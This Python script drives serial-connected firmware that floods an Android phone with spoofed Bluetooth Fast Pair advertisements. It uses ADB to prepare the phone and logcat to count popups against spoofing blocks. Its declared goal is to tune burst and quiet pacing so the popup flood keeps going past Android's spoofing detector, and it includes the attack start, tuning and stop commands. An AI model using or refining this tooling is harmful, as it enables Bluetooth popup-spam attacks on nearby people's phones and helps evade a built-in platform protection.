#!/usr/bin/env python3
"""Long-run duty-cycle sustain test. Does pacing (burst/quiet) keep Fast Pair popups coming in
waves over many minutes instead of the detector locking the flood out after ~1 min?

Usage: python -I duration_test.py [attack=7] [cast=2] [dwell=4] [iv=150] [burst=40] [quiet=35] [window=420]
"""
import sys, time, subprocess, serial

PORT = "COM22"
ADB = r"C:\Users\Timot\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe"

attack = int(sys.argv[1]) if len(sys.argv) > 1 else 7
cast   = int(sys.argv[2]) if len(sys.argv) > 2 else 2
dwell  = int(sys.argv[3]) if len(sys.argv) > 3 else 4
iv     = int(sys.argv[4]) if len(sys.argv) > 4 else 150
burst  = int(sys.argv[5]) if len(sys.argv) > 5 else 40
quiet  = int(sys.argv[6]) if len(sys.argv) > 6 else 35
window = int(sys.argv[7]) if len(sys.argv) > 7 else 420

def frame(p):
    b = bytes([0xAA, 0x01, 0, 0, 1, len(p) & 0xFF, (len(p) >> 8) & 0xFF]) + p
    x = 0
    for z in b:
        x ^= z
    return b + bytes([x])

def scanner_ready():
    subprocess.run([ADB, "shell", "am", "force-stop", "com.google.android.gms"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run([ADB, "shell", "svc", "power", "stayon", "usb"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run([ADB, "shell", "input", "keyevent", "KEYCODE_WAKEUP"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.run([ADB, "shell", "wm", "dismiss-keyguard"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1)
    subprocess.run([ADB, "logcat", "-c"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    for _ in range(30):
        out = subprocess.run([ADB, "logcat", "-d"], capture_output=True, text=True, errors="replace").stdout
        if "NearbyDiscovery" in out:
            return True
        time.sleep(2)
    return False

print(f"=== LONG-RUN sustain: attack=0x{attack:02X} cast={cast} dwell={dwell}s iv={iv}ms "
      f"burst={burst}s quiet={quiet}s window={window}s ===", flush=True)
print(f"  scanner_ready={scanner_ready()}", flush=True)

s = serial.Serial(PORT, 115200, timeout=0.2); time.sleep(3.5); s.reset_input_buffer()
# tune: iv, macHold(=cast), variant0, dwell, cooldown45, burst, quiet
s.write(frame(bytes([0x7A, iv & 0xFF, cast & 0xFF, 0, dwell & 0xFF, 45, burst & 0xFF, quiet & 0xFF]))); s.flush(); time.sleep(0.3)
s.write(frame(bytes([0x77, attack & 0xFF]))); s.flush(); time.sleep(0.4)
s.reset_input_buffer(); s.write(frame(bytes([0x79]))); s.flush(); time.sleep(0.35)
r = s.read(256); i = r.find(0xDB)
print(f"  firmware status (run,attack,pkts)={(r[i+1],r[i+2],int.from_bytes(r[i+3:i+7],'little')) if i>=0 and len(r)-i>=7 else r[:30]}", flush=True)
s.close()

subprocess.run([ADB, "logcat", "-c"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
nb = window // 30 + 1
bpop = [0]*nb; bblk = [0]*nb
pops = blks = 0
first_pop = None
p = subprocess.Popen([ADB, "logcat", "-v", "brief"], stdout=subprocess.PIPE, text=True, errors="replace")
t0 = time.time()
try:
    while time.time() - t0 < window:
        line = p.stdout.readline()
        if not line:
            continue
        low = line.lower()
        if "fastpair" not in low and "nearby" not in low and "halfsheet" not in low:
            continue
        el = time.time() - t0
        b = int(el // 30)
        if "should trigger a half sheet" in low:
            pops += 1; bpop[b] += 1
            if first_pop is None:
                first_pop = el
        elif "spoofing" in low or "blocking" in low:
            blks += 1; bblk[b] += 1
finally:
    p.terminate()

# stop attack
s = serial.Serial(PORT, 115200, timeout=0.2); time.sleep(3.5)
s.write(frame(bytes([0x78]))); s.flush(); time.sleep(0.3); s.close()

print(f"\n=== RESULT over {window}s ({window/60:.1f} min) ===", flush=True)
print(f"  popups total : {pops}  ({pops*60.0/window:.1f}/min)", flush=True)
print(f"  blocks total : {blks}", flush=True)
print(f"  first popup  : {('%.0fs' % first_pop) if first_pop is not None else 'none'}", flush=True)
print(f"  per-30s popups: {bpop[:window//30]}", flush=True)
print(f"  per-30s blocks: {bblk[:window//30]}", flush=True)
# "sustained" = popups still arriving in the last third of the run
last_third = bpop[(window//30)*2//3 : window//30]
print(f"  popups in final third: {sum(last_third)} -> {'SUSTAINED' if sum(last_third) > 0 else 'DIED OFF'}", flush=True)
